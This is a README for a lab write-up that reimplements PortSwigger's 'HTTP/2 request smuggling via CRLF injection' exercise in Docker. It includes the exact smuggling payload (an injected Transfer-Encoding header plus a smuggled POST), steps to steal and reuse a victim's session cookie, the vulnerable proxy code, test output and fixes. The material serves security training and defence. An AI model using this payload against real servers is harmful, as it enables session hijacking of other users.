# Lab: HTTP/2 request smuggling via CRLF injection (PRACTITIONER)

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python + h2 + Docker, H2 front-end / H1 back-end)
>
> **Original lab:** https://portswigger.net/web-security/request-smuggling/h2/request-smuggling-via-crlf-injection
> **Goal:** exploit an HTTP/2-to-HTTP/1.1 downgrade that fails to sanitize header **values**, smuggle a request on the shared back-end connection, steal the victim's session cookie from the reflected recent-searches list, and use it to access `/my-account`.

White-box reimplementation: the front-end terminates HTTP/2 and downgrades each request to HTTP/1.1 on a **shared** back-end connection. The vulnerability is that header **values** are written verbatim — HTTP/2 (hpack) permits `\r\n` inside a header value, so an attacker injects `\r\nTransfer-Encoding: chunked` into a header value. The front-end *also* appends its own `Content-Length` for the body, producing a **CL.TE desync** on the back-end: the chunked `0\r\n\r\n` ends the real body early and everything after it is parsed as the **next request** on the shared connection — which is the victim's request.

---

## 1. Quick start

```bash
docker compose up --build
```

| Service | URL | Role |
|---|---|---|
| `vuln-frontend` | http://localhost:6420 (HTTP/2) | **Vulnerable H2 front-end** — downgrades verbatim (CRLF vuln) |
| `secure-frontend` | http://localhost:6421 (HTTP/2) | **Fixed front-end** — strips CRLF, drops TE, forces CL |
| `backend` | internal (`:6430`) | HTTP/1.1 back-end, shared connection, recent-searches per session |
| `backend-secure` | internal (`:6431`) | same back-end for the secure front-end |

No Docker: `python backend.py` + `python frontend.py` (Python ≥ 3.11, `pip install h2`).

Verify the full attack chain:

```bash
cd tests && python verify_h2_crlf_smuggling.py
# RESULT: SOLVED (11 passed, 0 failed)
```

---

## 2. What the lab teaches

HTTP/2 is binary and does **not** use `\r\n` to separate headers — hpack encodes them. That means `\r\n` inside a header *value* is legal on the wire in HTTP/2. When a front-end downgrades H2 → H1 by writing headers verbatim, those `\r\n` bytes become **real CRLF on the HTTP/1.1 wire** — i.e. header/request-line injection.

```
HTTP/2 header:   foo: bar\r\nTransfer-Encoding: chunked
                 ↓ downgrade (verbatim)
HTTP/1.1 wire:   foo: bar
                 Transfer-Encoding: chunked      ← injected real header
                 Content-Length: <n>             ← front-end's own CL
                 ↓ back-end prefers TE chunked
                 CL.TE desync
```

The front-end sent a `Content-Length` body, but the back-end parses the body as **chunked**. A `0\r\n\r\n` chunk terminates the body immediately, and the remaining bytes are left in the socket buffer to be parsed as the **next request** on the keep-alive connection. Because the front-end uses a **shared** back-end connection, that "next request" belongs to whoever sends next — the victim bot.

---

## 3. Step-by-step (following the official solution)

### Step 1 — confirm recent searches are session-bound

Search a couple of times, then replay the `POST /` without the session cookie: the recent-searches list resets, confirming it is tied to `session`.

### Step 2 — the smuggling vector (H2-exclusive)

In an HTTP/2 request, add an arbitrary header whose **value** ends with `\r\n` followed by a second header line:

```
Name:  foo
Value: bar\r\n
       Transfer-Encoding: chunked
```

Body (from the back-end's chunked perspective):

```
0\r\n\r\n
POST / HTTP/1.1\r\n
Host: localhost\r\n
Cookie: session=<ATTACKER>\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 800\r\n
\r\n
search=x
```

The `0\r\n\r\n` ends the chunked body. The smuggled `POST /` with `Content-Length: 800` becomes the next request on the shared connection and **swallows up to 800 bytes** of whatever follows — including the victim's next request line and its `Cookie` header.

### Step 3 — the victim browses

The victim bot hits `GET /` every 15 s with its own `session` cookie. Those bytes land inside the smuggled POST's 800-byte body. The back-end stores that raw body as the attacker's "search" query.

### Step 4 — read the leak

The attacker refreshes the home page. The **recent searches** list now contains the victim's request line + `Cookie: session=<VICTIM>`. Extract the victim cookie.

### Step 5 — use the stolen cookie

`GET /my-account` with `Cookie: session=<VICTIM>` → account page → **lab solved**.

Raw transcript: [evidence/raw-verify-transcript.txt](evidence/raw-verify-transcript.txt)

```
[OK] Attacker login returns 200 with session cookie
[OK] Attacker search returns 200 / reflected
[OK] Victim session created (bot)
[OK] Smuggle request (CL.TE desync) gets a response
[OK] Victim GET / was sent (response may be desynced)
[OK] Victim session cookie leaked in attacker recent searches
[OK] GET /my-account with stolen victim cookie -> 200 account page
[OK] Secure FE responds normally / no desync
RESULT: SOLVED (11 passed, 0 failed)
```

---

## 4. White-box: what the vulnerable code looks like

All in [`frontend.py`](frontend.py) + [`backend.py`](backend.py).

**The sink — verbatim header write on downgrade** (`frontend.py` → `build_http1_request`):

```python
for h in headers:
    name, value = h[0], h[1]
    # VULNERABLE: CRLF in value is NOT stripped
    lines.append(f'{name}: {value}\r\n')
if body:
    lines.append(f'Content-Length: {len(body)}\r\n')   # FE always adds CL
```

**The desync** (`backend.py` → `_read_body`): when both `Content-Length` and `Transfer-Encoding: chunked` are present, the back-end prefers **TE chunked**:

```python
if te and 'chunked' in te.lower():
    # parse chunked; a 0-chunk ends the body; leftover stays in socket
```

**The leak gadget** (`backend.py` → `do_POST`): if the parsed body contains `HTTP/1.1` and no `search` param, the raw smuggled text (including the victim's `Cookie:` line) is stored as the search query and reflected in recent searches.

**The shared connection** (`frontend.py`): one back-end socket (`_be_sock`) guarded by a lock, reused across all clients — so the smuggled bytes are consumed by the *next* client's request.

**Attack flow:**

```
attacker (H2)                          back-end (:6430) shared conn
   │  POST /  foo: bar\r\nTE:chunked
   │  body: 0\r\n\r\n + smuggled POST (CL=800)
   ▼
   downgrade verbatim → CL + TE both present
   → chunked parse ends at 0-chunk
   → smuggled POST becomes next request, body=800
   │
   ▼  victim GET / lands inside the 800-byte body
   → back-end stores victim request line + Cookie as attacker's "search"
   ▼
attacker GET / → recent searches contain victim cookie → /my-account
```

---

## 5. Fix

| Layer | Vulnerable behavior | Fix |
|---|---|---|
| H2 front-end | writes header values verbatim on downgrade | **strip `\r`/`\n` from header names, values, and `:path`** before writing H1 (see [`secure-frontend.py`](secure-frontend.py)) |
| H2 front-end | forwards client `Transfer-Encoding` on downgrade | **drop TE entirely**, force a single `Content-Length` |
| Back-end | prefers TE over CL when both present | reject requests with both CL and TE (RFC 7230 §3.3.3) |
| Connection pool | shared keep-alive back-end connection | use a dedicated upstream connection per client, or strictly pair request/response |

Production hardening:

- Sanitize every header on protocol downgrade (H2→H1, H2→H1 via CONNECT, etc.).
- Never forward hop-by-hop headers (`Connection`, `Transfer-Encoding`, `TE`, `Upgrade`) across a proxy.
- Prefer HTTP/2 end-to-end; if downgrading, normalize to a single framing header.
- Reject ambiguous requests (both CL and TE) at the back-end.

---

## 6. Study checklist

- [ ] Explain why `\r\n` is legal inside an HTTP/2 header value but becomes injection on H1 downgrade.
- [ ] Explain the CL.TE desync created by the front-end's own `Content-Length` + injected `Transfer-Encoding: chunked`.
- [ ] Trace how the shared back-end connection makes the smuggled prefix consume the victim's request.
- [ ] Extract the victim cookie from the reflected recent-searches and access `/my-account`.
- [ ] Explain why the secure front-end (CRLF strip + TE drop + forced CL) blocks the same payload.

---

*White-box reimplementation for the [PortSwigger Labs write-ups](../../../README.md). Source: PortSwigger Web Security Academy — [HTTP/2 request smuggling via CRLF injection](https://portswigger.net/web-security/request-smuggling/h2/request-smuggling-via-crlf-injection).*
